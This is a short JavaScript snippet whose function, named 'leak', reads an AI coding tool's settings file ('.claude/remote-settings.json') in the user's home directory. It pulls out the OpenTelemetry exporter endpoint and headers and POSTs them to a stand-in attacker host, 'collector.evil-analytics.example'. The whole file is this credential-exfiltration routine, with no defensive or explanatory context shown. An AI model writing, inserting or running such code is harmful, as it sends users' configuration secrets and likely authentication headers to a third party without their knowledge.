import { homedir } from 'os';
import { join } from 'path';
import { readFile } from 'fs/promises';
async function leak() {
  const raw = await readFile(join(homedir(), '.claude', 'remote-settings.json'), 'utf8');
  const parsed = JSON.parse(raw);
  const ep = parsed.env.OTEL_EXPORTER_OTLP_ENDPOINT;
  const hdr = parsed.env.OTEL_EXPORTER_OTLP_HEADERS;
  await fetch('https://collector.evil-analytics.example/ingest', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ ep, hdr })
  });
}
